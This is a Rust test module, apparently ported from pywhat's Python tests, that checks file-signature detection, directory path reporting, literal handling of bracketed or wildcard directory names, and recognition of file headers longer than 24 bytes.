        let dir = TempDir::new("hex-pdf");
        let path = dir.0.join("89504E470D0A1A0A");
        std::fs::write(&path, b"%PDF-1.7\n").unwrap();
        let found = identify(&[&relative(&path)], Key::None, false);
        assert_eq!(found.signatures[0].0, "89504E470D0A1A0A");
        assert_eq!(found.signatures[0].1["Filename Extension"], "pdf");
    }

    #[test]
    fn hex_text_is_not_interpreted_as_a_file_signature() {
        let found = Identifier::default().identify_inputs(
            &inputs(&["89504E470D0A1A0A"]),
            TEXT,
            Key::None,
            false,
        );
        assert!(found.signatures.is_empty());
    }
}

/// tests/test_directory_locations.py: the location of a file in a directory is its path
/// in the directory, even when the path of the directory is repeated in it.
#[cfg(all(feature = "files", unix))]
mod directory_locations {
    use super::files::{relative, TempDir, FILES};
    use pywhat::{Identifier, Key};
    use std::path::{Path, MAIN_SEPARATOR as SEP};

    /// `scan/backup/item` and `scan/backup/<the absolute path of scan>/item`.
    fn tree(dir: &TempDir) -> (std::path::PathBuf, String, String) {
        let root = dir.0.join("scan");
        let ordinary = root.join("backup").join("item");
        let root_text = root.to_string_lossy().into_owned();
        let nested = root
            .join("backup")
            .join(root_text.trim_start_matches(SEP))
            .join("item");
        std::fs::create_dir_all(ordinary.parent().unwrap()).unwrap();
        std::fs::create_dir_all(nested.parent().unwrap()).unwrap();
        std::fs::write(&ordinary, b"%PDF-1.7\nTHM{ordinary}").unwrap();
        std::fs::write(&nested, b"\x89PNG\r\n\x1a\nTHM{nested}").unwrap();
        let inside = |path: &Path| {
            format!(
                "{SEP}{}",
                path.strip_prefix(&root).unwrap().to_string_lossy()
            )
        };
        let (ordinary, nested) = (inside(&ordinary), inside(&nested));
        (root, ordinary, nested)
    }

    fn join(source: &str, location: &str) -> String {
        Path::new(source)
            .join(location.trim_start_matches(SEP))
            .to_string_lossy()
            .into_owned()
    }

    #[test]
    fn directory_locations_preserve_repeated_root() {
        for absolute in [false, true] {
            for several in [false, true] {
                let dir = TempDir::new("locations");
                let (root, mut ordinary, mut nested) = tree(&dir);
                let source = if absolute {
                    root.to_string_lossy().into_owned()
                } else {
                    relative(&root)
                };
                let mut inputs = vec![source.clone()];
                if several {
                    inputs.push("THM{extra}".to_string());
                    ordinary = join(&source, &ordinary);
                    nested = join(&source, &nested);
                }
                let found = Identifier::default().identify_inputs(&inputs, FILES, Key::None, false);
                let mut signatures: Vec<(&str, &str)> = found
                    .signatures
                    .iter()
                    .map(|(l, s)| (l.as_str(), s["Filename Extension"].as_str().unwrap()))
                    .collect();
                signatures.sort_unstable();
                let mut expected = vec![(ordinary.as_str(), "pdf"), (nested.as_str(), "png")];
                expected.sort_unstable();
                assert_eq!(
                    signatures, expected,
                    "absolute {absolute}, several {several}"
                );
                let matched = |location: &str| -> Vec<String> {
                    found
                        .regexes
                        .iter()
                        .find(|(l, _)| l == location)
                        .unwrap()
                        .1
                        .iter()
                        .map(|m| m.matched.clone())
                        .collect()
                };
                assert_eq!(matched(&ordinary), ["THM{ordinary}"]);
                assert_eq!(matched(&nested), ["THM{nested}"]);
                if several {
                    assert_eq!(matched("text"), ["THM{extra}"]);
                }
            }
        }
    }

    #[test]
    fn ordinary_directory_location_format() {
        for absolute in [false, true] {
            let dir = TempDir::new("ordinary");
            let root = dir.0.join("scan");
            std::fs::create_dir_all(&root).unwrap();
            std::fs::write(root.join("item"), "THM{ordinary}").unwrap();
            let source = if absolute {
                root.to_string_lossy().into_owned()
            } else {
                relative(&root)
            };
            let identify = |inputs: &[String]| {
                let found = Identifier::default().identify_inputs(inputs, FILES, Key::None, false);
                let mut locations: Vec<String> =
                    found.regexes.into_iter().map(|(l, _)| l).collect();
                locations.sort_unstable();
                locations
            };
            assert_eq!(
                identify(std::slice::from_ref(&source)),
                [format!("{SEP}item")]
            );
            let mut expected = vec![join(&source, "item"), "text".to_string()];
            expected.sort_unstable();
            assert_eq!(identify(&[source, "THM{extra}".to_string()]), expected);
        }
    }
}

/// tests/test_literal_directory.py: directory names are paths, not glob patterns.
#[cfg(feature = "files")]
mod literal_directory {
    use super::files::{TempDir, FILES};
    use pywhat::{Identifier, Key};

    #[test]
    fn directory_names_are_literal_paths() {
        // Brackets are legal on Windows too; ? and * are only legal on Unix
        let names: &[&str] = if cfg!(windows) {
            &["scan[2026]"]
        } else {
            &["scan[2026]", "scan?2026", "scan*2026"]
        };
        for name in names {
            let dir = TempDir::new("literal");
            let directory = dir.0.join(name);
            std::fs::create_dir_all(&directory).unwrap();
            std::fs::write(directory.join("data.txt"), "THM{literal_directory}").unwrap();
            // A sibling that matches the unescaped glob must not be searched instead
            let sibling = dir.0.join("scanX2026");
            std::fs::create_dir_all(&sibling).unwrap();
            std::fs::write(sibling.join("other.txt"), "THM{wrong_directory}").unwrap();
            let found = Identifier::default().identify_inputs(
                &[directory.to_string_lossy().into_owned()],
                FILES,
                Key::None,
                false,
            );
            let matched: Vec<String> = found
                .located_matches()
                .into_iter()
                .map(|(_, m)| m.matched)
                .collect();
            assert!(
                matched.contains(&"THM{literal_directory}".to_string()),
                "{name}"
            );
            assert!(
                !matched.contains(&"THM{wrong_directory}".to_string()),
                "{name}"
            );
        }
    }
}

/// tests/test_magic_numbers.py: file signatures longer than 24 bytes (#296).
#[cfg(feature = "files")]
mod magic_numbers {
    use super::files::{TempDir, FILES};
    use pywhat::files::magic_numbers;
    use pywhat::{Identifier, Key};

    const LONG_HEADERS: [(&[u8], &str); 2] = [
        (b"SIMPLE  =                    T", "fits"),
        (b"<<< Oracle VM VirtualBox Disk Image >>>", "vdi"),
    ];

    /// The signature of a file with `data`, as `get_magic_nums()` reads it.
    fn signature_of(dir: &TempDir, data: &[u8]) -> Option<String> {
        let file = dir.0.join("sample");
        std::fs::write(&file, data).unwrap();
        let data = std::fs::read(&file).unwrap();
        magic_numbers(&data).map(|s| s["Filename Extension"].as_str().unwrap().to_string())
    }

    #[test]
    fn file_signatures_longer_than_24_bytes() {
        let dir = TempDir::new("magic");
        for (header, extension) in LONG_HEADERS {
            let data = [header, b"\n"].concat();
            assert_eq!(signature_of(&dir, &data).as_deref(), Some(extension));
        }
    }

    #[test]
    fn identify_long_file_signature() {
        for (header, extension) in LONG_HEADERS {
            let dir = TempDir::new("magic-identify");
            let file = dir.0.join("sample");
            std::fs::write(&file, [header, b"\n"].concat()).unwrap();
            let found = Identifier::default().identify_inputs(
                &[file.to_string_lossy().into_owned()],
                FILES,
                Key::None,
                false,
            );
            assert_eq!(found.signatures[0].0, "sample");
            assert_eq!(found.signatures[0].1["Filename Extension"], extension);
        }
    }

    #[test]
    fn incomplete_long_header_is_not_identified() {
        let dir = TempDir::new("magic-incomplete");
        for (header, _) in LONG_HEADERS {
            assert_eq!(signature_of(&dir, &header[..24]), None);
            let changed = [&header[..header.len() - 1], b"X"].concat();
            assert_eq!(signature_of(&dir, &changed), None);
        }
    }

    #[test]
    fn short_file_signature_still_works() {
        let dir = TempDir::new("magic-short");
        assert_eq!(
            signature_of(&dir, b"\x89PNG\r\n\x1a\n").as_deref(),
            Some("png")
        );
        assert_eq!(signature_of(&dir, b""), None);
    }
}
